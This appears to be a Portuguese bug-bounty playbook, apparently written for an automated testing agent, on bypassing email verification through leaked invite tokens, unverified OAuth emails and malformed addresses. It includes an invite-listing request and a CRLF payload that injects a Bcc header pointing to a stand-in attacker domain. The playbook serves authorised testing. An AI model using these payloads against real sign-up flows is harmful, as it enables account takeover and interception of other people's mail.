---
title: Misconfig — Bypass de verificação de e-mail
tags: [misconfig, email, verificacao, invite-key, confirmation-token, signup, oauth, salesforce, crlf]
upstream: hexbrainai.com (HackerOne #1040047 WordPress invite, #229619 Shopify token, #617896 GitLab/Salesforce, #1428385 Dropbox HelloFax, #815085 %0d%0a)
---

# Misconfig — bypass de verificação de e-mail

> Verificação de e-mail existe para provar que o usuário controla o endereço.
> Ela é bypassada quando o **token/link** vaza para outra pessoa, quando o OAuth
> confia no e-mail sem verificar, ou quando o parser aceita endereços inválidos.
> A prova é criar/confirmar uma conta com e-mail que você **não** controla.

## Quando usar

- Fluxos de signup, convite, troca de e-mail, verificação, "reenviar".
- Integração OAuth/SSO (Salesforce, Google, SAML) que traz e-mail.
- Você vê `invite_key`, `confirmation-token`, `verification_url` em respostas.

## 1. Token/link de convite vazado

WordPress #1040047: o convite trazia `invite_key` e `link` no JSON
(`/rest/v1.1/sites/{id}/invites`), visíveis ao **quem convidou** → criar conta em
nome de qualquer e-mail sem acessá-lo.

```http
GET /rest/v1.1/sites/ID/invites?status=all&number=100
# resposta contém "invite_key" e "link" -> abrir e completar cadastro
```

Shopify #229619: a URL de troca de e-mail
`/email-change/<Confirmation-TOKEN>/resend` expunha o token, permitindo confirmar
um e-mail que não é seu.

Teste: cada resposta que contém token/link de verificação é candidata — abra o
link em outra sessão/navegador e veja se confirma sem acesso ao e-mail.

## 2. OAuth/SSO confia no e-mail sem verificar

GitLab #617896 (CVE-2019-5486): login com **Salesforce** permitia signup com
qualquer domínio, porque o admin Salesforce cria usuário com e-mail arbitrário; o
GitLab confiou no e-mail do IdP sem verificação.

Teste: crie uma conta no IdP (ou use um IdP de teste) com o e-mail alvo e faça
SSO no alvo; se entra sem verificar, é bypass de allowlist/verificação.

## 3. Endereços inválidos / CRLF

HackerOne #815085: signup aceitava e-mail com `%` e `%0d%0a` (CRLF) → lixo no
banco, contas duplicadas, possível injeção de header em e-mail.

```
email=vitima@alvo.com%0d%0aBcc:atacante@evil.tld@x.com
email=vitima%@x.com
```

Teste: `%0d%0a`, `%`, `+`, múltiplos `@`, unicode lookalike, pontos
consecutivos. Verifique se a conta é criada e se o e-mail de verificação sai
para onde deveria.

## 4. Reuso de caixa / alias

Dropbox HelloFax #1428385: validação de e-mail mal configurada permitia enviar fax
da conta de qualquer um. Padrão: confiar em e-mail como identidade sem provar
posse (aliases `+`, domínios reciclados).

## 5. Impacto

| Bypass | Severidade |
|---|---|
| Criar conta com e-mail de terceiro e usá-la | High |
| Confirmar troca de e-mail de outro (ATO) | Critical |
| Bypass de allowlist de domínio corporativo | High |
| Lixo/duplicata no banco (sem uso) | Low |

## Evidência mínima (`record_finding`)

- `fluxo` + o token/link ou a resposta OAuth.
- `evidence`: conta criada/confirmada com e-mail que você não controla (mostre o
  e-mail alvo e o sucesso), ou o token extraído da resposta.
- `control_evidence`: o fluxo normal exigindo clique no e-mail; e um e-mail
  **seu** funcionando como esperado.
- `impact`: conta/identidade assumida.

## Cobertura (`record_coverage`)

- `token-vazado` — link/token exposto na resposta?
- `oauth` — IdP entrega e-mail sem verificação?
- `crlf` — `%0d%0a`/`%` aceitos?
- `conta-criada` — você completou o cadastro?
- `impacto` — ATO/allowlist?

## Falsos positivos e kill signals

- Token exige **clique no e-mail** e você não o recebe → cadeia quebrada.
- OAuth valida `email_verified` do IdP.
- Endereço inválido é **rejeitado** na criação.
- Conta criada mas **não ativada** (não loga).
- Link de convite só funciona para o e-mail convidado (binding).

## Orçamento e parada

- Teste token/link primeiro (mais direto); depois OAuth; depois CRLF.
- Prova mínima: conta ativa com e-mail não controlado, ou confirmação de troca.
- Use sempre um e-mail alvo **seu**/controlado; não assuma conta real de terceiro.
